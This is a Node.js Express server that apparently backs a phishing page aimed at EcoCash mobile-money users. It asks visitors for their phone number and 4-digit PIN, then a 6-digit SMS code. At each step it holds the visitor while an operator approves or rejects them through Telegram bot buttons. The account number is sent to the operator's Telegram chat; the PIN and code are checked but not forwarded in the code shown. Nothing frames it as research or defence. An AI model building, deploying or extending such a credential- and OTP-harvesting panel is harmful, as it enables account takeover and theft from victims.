const express = require("express");
const path = require("path");

const app = express();
const PORT = process.env.PORT || 3000;

app.use(express.json());
app.use(express.urlencoded({ extended: true }));
app.use(express.static(path.join(__dirname)));

const sessions = new Map();

function normalizeEcoCash(input) {
  const digits = String(input || "").replace(/\D/g, "");
  if (digits.length === 10 && digits.startsWith("0")) return `+263${digits.slice(1)}`;
  if (digits.length === 9) return `+263${digits}`;
  if (digits.length === 12 && digits.startsWith("263")) return `+${digits}`;
  return null;
}

async function telegramApi(method, payload) {
  const token = process.env.TELEGRAM_BOT_TOKEN;
  if (!token) return null;

  const res = await fetch(`https://api.telegram.org/bot${token}/${method}`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(payload)
  });

  const data = await res.json();
  if (!data.ok) {
    console.error(`Telegram ${method} error:`, data);
  }
  return data;
}

async function sendApprovalRequest(session, stepNum) {
  const chatId = process.env.TELEGRAM_CHAT_ID;
  if (!chatId) return;

  const title =
    stepNum === 1
      ? "Step 1: EcoCash Number & PIN Submitted"
      : "Step 3: 6-Digit SMS Code Submitted";

  const text =
    `🔔 *Admin Approval Needed*\n` +
    `Account: \`${session.ecocash}\`\n` +
    `Stage: ${title}\n` +
    `Session: \`${session.id}\``;

  await telegramApi("sendMessage", {
    chat_id: chatId,
    text,
    parse_mode: "Markdown",
    reply_markup: {
      inline_keyboard: [
        [
          { text: "✅ Accept", callback_data: `approve:${stepNum}:${session.id}` },
          { text: "❌ Reject", callback_data: `reject:${stepNum}:${session.id}` }
        ]
      ]
    }
  });
}

// Step 1: User submits EcoCash number + PIN
app.post("/api/submit-step1", async (req, res) => {
  const ecocash = normalizeEcoCash(req.body.ecocash);
  const pin = String(req.body.pin || "").trim();

  if (!ecocash) {
    return res.status(400).json({ error: "Enter a valid 9-digit EcoCash number after +263." });
  }
  if (!/^\d{4}$/.test(pin)) {
    return res.status(400).json({ error: "Enter all 4 digits of your PIN." });
  }

  const id = `${Date.now().toString(36)}-${Math.random().toString(36).slice(2, 6)}`;
  const session = {
    id,
    ecocash,
    status: "PENDING_STEP_1", // PENDING_STEP_1 | STEP_1_APPROVED | STEP_1_REJECTED | PENDING_STEP_3 | APPROVED | REJECTED
    createdAt: new Date().toISOString()
  };
  sessions.set(id, session);

  await sendApprovalRequest(session, 1);
  return res.json({ sessionId: id, ecocash, status: session.status });
});

// Step 3: User submits 6-digit SMS code
app.post("/api/submit-step3", async (req, res) => {
  const session = sessions.get(req.body.sessionId);
  const sms = String(req.body.sms || "").trim();

  if (!session) {
    return res.status(404).json({ error: "Session expired. Please start over." });
  }
  if (!/^\d{6}$/.test(sms)) {
    return res.status(400).json({ error: "Enter all 6 digits of your SMS code." });
  }

  session.status = "PENDING_STEP_3";
  await sendApprovalRequest(session, 3);
  return res.json({ sessionId: session.id, status: session.status });
});

// Browser polls this every 2 seconds to know when you clicked Accept/Reject
app.get("/api/session/:id", (req, res) => {
  const session = sessions.get(req.params.id);
  if (!session) {
    return res.status(404).json({ error: "Session not found." });
  }
  return res.json({
    sessionId: session.id,
    ecocash: session.ecocash,
    status: session.status
  });
});

// Telegram Webhook: receives button clicks from Telegram
app.post("/api/telegram-webhook", async (req, res) => {
  const cb = req.body && req.body.callback_query;
  if (!cb) return res.sendStatus(200);

  const authorizedChatId = String(process.env.TELEGRAM_CHAT_ID || "");
  if (authorizedChatId && String(cb.message.chat.id) !== authorizedChatId) {
    await telegramApi("answerCallbackQuery", {
      callback_query_id: cb.id,
      text: "Unauthorized admin.",
      show_alert: true
    });
    return res.sendStatus(200);
  }

  const [action, stepStr, sessionId] = String(cb.data || "").split(":");
  const session = sessions.get(sessionId);

  if (!session) {
    await telegramApi("answerCallbackQuery", {
      callback_query_id: cb.id,
      text: "Session not found or server restarted.",
      show_alert: true
    });
    return res.sendStatus(200);
  }

  let decisionLabel = "";
  if (stepStr === "1") {
    if (action === "approve") {
      session.status = "STEP_1_APPROVED";
      decisionLabel = "✅ ACCEPTED (Proceeding to SMS step)";
    } else {
      session.status = "STEP_1_REJECTED";
      decisionLabel = "❌ REJECTED at Step 1";
    }
  } else if (stepStr === "3") {
    if (action === "approve") {
      session.status = "APPROVED";
      decisionLabel = "✅ ACCEPTED (Verification Complete)";
    } else {
      session.status = "REJECTED";
      decisionLabel = "❌ REJECTED at SMS step";
    }
  }

  // Stop the button loading spinner in Telegram
  await telegramApi("answerCallbackQuery", {
    callback_query_id: cb.id,
    text: decisionLabel
  });

  // Update the Telegram message and remove the buttons so it can't be clicked twice
  const updatedText =
    `Account: \`${session.ecocash}\`\n` +
    `Step ${stepStr} Decision: *${decisionLabel}*`;

  await telegramApi("editMessageText", {
    chat_id: cb.message.chat.id,
    message_id: cb.message.message_id,
    text: updatedText,
    parse_mode: "Markdown",
    reply_markup: { inline_keyboard: [] }
  });

  return res.sendStatus(200);
});

app.get("*", (req, res) => {
  res.sendFile(path.join(__dirname, "index.html"));
});

app.listen(PORT, async () => {
  console.log(`Server running on port ${PORT}`);

  // Automatically register Telegram webhook using Render's external URL
  const externalUrl = process.env.RENDER_EXTERNAL_URL;
  if (externalUrl && process.env.TELEGRAM_BOT_TOKEN) {
    const webhookUrl = `${externalUrl}/api/telegram-webhook`;
    const result = await telegramApi("setWebhook", {
      url: webhookUrl,
      allowed_updates: ["callback_query", "message"]
    });
    console.log("Telegram webhook registration:", result);
  }
});
